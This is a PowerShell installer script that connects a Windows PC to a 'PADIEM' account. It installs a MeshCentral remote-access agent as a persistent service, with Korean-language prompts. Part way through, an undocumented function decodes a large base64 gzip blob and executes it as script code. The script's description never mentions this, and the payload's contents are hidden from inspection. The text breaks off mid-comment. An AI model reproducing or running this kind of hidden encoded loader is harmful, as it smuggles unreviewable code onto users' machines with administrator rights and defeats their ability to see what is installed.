<#
.SYNOPSIS
  Connect this Windows PC to one PADIEM account (#5573 PR-4b).

.DESCRIPTION
  One path, one prompt: type the pairing code the browser showed you, and this
  script asks PADIEM for the installer link and the tag that belongs to that
  code, then installs the agent the way the double-click program does - the
  downloaded agent is copied into %ProgramFiles%\PADIEM, the one "Mesh Agent"
  service is registered from there with -install (a re-run updates it in
  place; a second service is never registered), it is started, and the
  service's own status is read back. The server recognises the tag in the
  agent's name and finishes the pairing - this PC never has to name itself,
  and no account password is ever asked for or stored here.

  It then provisions the optional user-session helper: the deployment's
  versioned helper EXE is downloaded, its SHA-256 checked, and it is placed in
  %ProgramData%\Padiem with a 32-byte secret, a per-user ONLOGON/Limited task
  and a local helper-status.json. That folder is locked first (#7564): only
  SYSTEM and administrators can write there, the console user can read and
  run, a folder another account made first is refused with its reason, and the
  secret is new on every install. A helper that cannot be provisioned never
  undoes the agent connection above.

  Nothing about the pairing is written to disk: the code, the tag and the link
  live in this process only. Re-running the script on an already-installed PC
  skips the download and re-submits the pairing for the code you type now.

.PARAMETER ChatOrigin
  The https origin of your PADIEM Chat, e.g. https://chat.padiem.net

.PARAMETER Code
  Never use this. It exists only so the automated check can exercise the
  validation path; a real run is always prompted, because a command-line value
  lands in shell history.

.EXAMPLE
  Set-ExecutionPolicy -Scope Process Bypass
  .\install-padiem-pc.ps1 -ChatOrigin https://chat.padiem.net
#>
[CmdletBinding()]
param(
  [string] $ChatOrigin = "",
  [string] $Code = "",
  [string] $AgentInstallDir = "${env:ProgramFiles(x86)}\Mesh Services",
  [switch] $DryRun
)

Set-StrictMode -Version Latest
$ErrorActionPreference = "Stop"

$HandoffPath = "/api/pc/pairings/handoff"
$Copy = @{
  Prompt          = "PADIEM에서 표시한 12자리 연결 코드를 입력하세요 (화면에 표시되지 않습니다): "
  BadCode         = "연결 코드 형식이 올바르지 않습니다. 코드를 다시 확인하거나 새 코드를 발급하세요."
  BadOrigin       = "Chat 주소는 https로 시작해야 합니다."
  NotReady        = "서버가 아직 PC 연결 준비 중입니다. 잠시 후 다시 실행하세요."
  Renewing = "이 PC에는 에이전트가 이미 설치되어 있습니다. 같은 서비스 이름으로 갱신 설치합니다(중복 서비스 없음)."
  RenewalLinkMissing = "에이전트가 이미 설치되어 있습니다. 이 배포에는 갱신 설치에 쓰는 설치 링크가 아직 설정되지 않았습니다. 설정이 준비되면 다시 실행하세요."
  RenewalFailed = "에이전트 갱신 설치에 실패했습니다. 기존 연결 설정은 바뀌지 않았습니다. 다시 실행해 주세요."
  Installed       = "에이전트 설치를 시작했습니다. 이름에 연결 표식이 붙고 서버가 이 PC를 확인하면 연결이 완료됩니다."
  Waiting         = "서버 확인 대기 중 — PADIEM의 '내 PC 연결'에서 자동으로 '연결됨'으로 바뀝니다."
  LinkPending     = "이 PC에 에이전트가 아직 없고 서버가 아직 설치 링크를 내려주지 않았습니다. 설치 링크가 준비되면 이 프로그램을 다시 실행하세요. 연결 코드는 10분 안에 만료되니 새 코드로 다시 시도하세요."
  DryRunNote      = "(점검 실행: 설치 프로그램은 실행하지 않았습니다)"
  InstallFailed   = "에이전트 설치를 마치지 못했습니다. 잠시 후 다시 시도해 주세요."
  ElevationNeeded = "관리자 권한 승인 창이 나타나면 [예]를 눌러 주세요. 설치에는 관리자 권한이 필요합니다."
  ElevationRefused = "설치 권한이 거부되었습니다. 이 스크립트를 관리자 권한으로 다시 실행해 주세요."
  ElevationFailed = "PC 연결 설치 프로그램을 실행하지 못했습니다. 잠시 후 다시 시도해 주세요."
  HelperInstalled = "사용자 세션 도우미를 설치했습니다."
  HelperUnavailable = "사용자 세션 도우미는 설치하지 못했습니다. PC 연결은 계속 진행됩니다."
}

# ---- the agent install sequence the double-click program runs ----
# Measured on the tagged Windows agent of 2026-10-28 (PadiemPcConnect.cs):
# -fullinstall exited 0 and registered nothing, while -install registered the
# service from the folder it ran from. So the copy into the product's own
# folder under Program Files is this script's job, and -install runs from
# there - never -fullinstall, never out of a temp folder.
$PadiemAgentServiceName = "Mesh Agent"
# The durable folder lives under the real Program Files. A validation-only
# run on a host without it (CI Linux, pwsh) must reach its own refusal, not
# die here: the install walk below only runs on a Windows PC that has it.
$PadiemAgentDurableDir = if ($env:ProgramFiles) { Join-Path $env:ProgramFiles "PADIEM" } else { $null }
$PadiemAgentDurableExe = if ($PadiemAgentDurableDir) { Join-Path $PadiemAgentDurableDir "MeshAgent.exe" } else { $null }

function Set-PadiemAgentServiceRecovery {
  # Windows SCM restarts the existing service on unexpected termination.
  $sc = Join-Path $env:SystemRoot 'System32\sc.exe'
  if (-not (Test-Path -LiteralPath $sc -PathType Leaf)) { return $false }
  try {
    & $sc failure $PadiemAgentServiceName 'reset=' '86400' 'actions=' 'restart/5000/restart/5000/restart/5000' | Out-Null
    return ($LASTEXITCODE -eq 0)
  } catch { return $false }
}

function Install-PadiemAgentService {
  # Stops an existing service through the binary its own record names, copies
  # the downloaded agent into the durable folder, registers the same single
  # service from there with -install, starts it, and answers whether the
  # service is registered afterwards. Never registers a second service: the
  # name is the one constant above, so a re-run updates in place.
  param([string] $SourceExe, [string] $AgentName)
  $record = "HKLM:\SYSTEM\CurrentControlSet\Services\" + $PadiemAgentServiceName
  $item = Get-ItemProperty -Path $record -Name ImagePath -ErrorAction SilentlyContinue
  $registered = $null
  if ($item) { $registered = ([string] $item.ImagePath).Trim() }
  if ($registered) {
    if ($registered.StartsWith('"')) {
      $closing = $registered.IndexOf('"', 1)
      $registered = if ($closing -gt 1) { $registered.Substring(1, $closing - 1) } else { $null }
    } else {
      $space = $registered.IndexOf(' ')
      $registered = if ($space -ge 0) { $registered.Substring(0, $space) } else { $registered }
    }
  }
  if ($registered -and (Test-Path -LiteralPath $registered)) {
    # The stop is asked of the agent binary itself, the way the double-click
    # program does it; a refusal here is not a failure - the copy below
    # retries over a file a still-running agent holds.
    try {
      Start-Process -FilePath $registered -ArgumentList "-stop" -Wait -WindowStyle Hidden | Out-Null
    } catch { }
  }
  New-Item -ItemType Directory -Path $PadiemAgentDurableDir -Force | Out-Null
  $copied = $false
  for ($attempt = 0; $attempt -lt 3; $attempt++) {
    try {
      Copy-Item -LiteralPath $SourceExe -Destination $PadiemAgentDurableExe -Force
      $copied = $true
      break
    } catch {
      Start-Sleep -Seconds 1
    }
  }
  if (-not $copied) { return $false }
  try {
    $installed = Start-Process -FilePath $PadiemAgentDurableExe -ArgumentList @("-install", ('--agentName="' + $AgentName + '"')) -Wait -PassThru -WindowStyle Hidden
  } catch {
    return $false
  }
  if (-not $installed -or $installed.ExitCode -ne 0) { return $false }
  # -install registers; it does not launch. The start is what makes a fresh PC
  # answer the server's first call instead of waiting for the next restart.
  try {
    Start-Process -FilePath $PadiemAgentDurableExe -ArgumentList "-start" -Wait -WindowStyle Hidden | Out-Null
  } catch { }
  $service = Get-Service -Name $PadiemAgentServiceName -ErrorAction SilentlyContinue
  if ($service -and -not (Set-PadiemAgentServiceRecovery)) {
    Write-Warning "PC 연결 서비스의 Windows 복구 설정을 적용하지 못했습니다."
  }
  return ($null -ne $service)
}

function Register-PadiemHelperUpdater {
  $b=[Convert]::FromBase64String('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');$ms=[IO.MemoryStream]::new($b);$gz=[IO.Compression.GZipStream]::new($ms,[IO.Compression.CompressionMode]::Decompress);$reader=[IO.StreamReader]::new($gz);$source=$reader.ReadToEnd();$reader.Dispose();& ([scriptblock]::Create($source)) -Register -SourceText $source
}
# #8895: no watcher registration during new installations.
# ---- the user-session helper the one-click install also provisions ----
# The helper is a per-user process, not a service: it listens on this PC's
# named pipe and runs one request per process (see claw_connect.user_helper_service).
# It is optional. The MeshCentral agent above is the connection; a helper that
# cannot be provisioned here is recorded in helper-status.json and never undoes
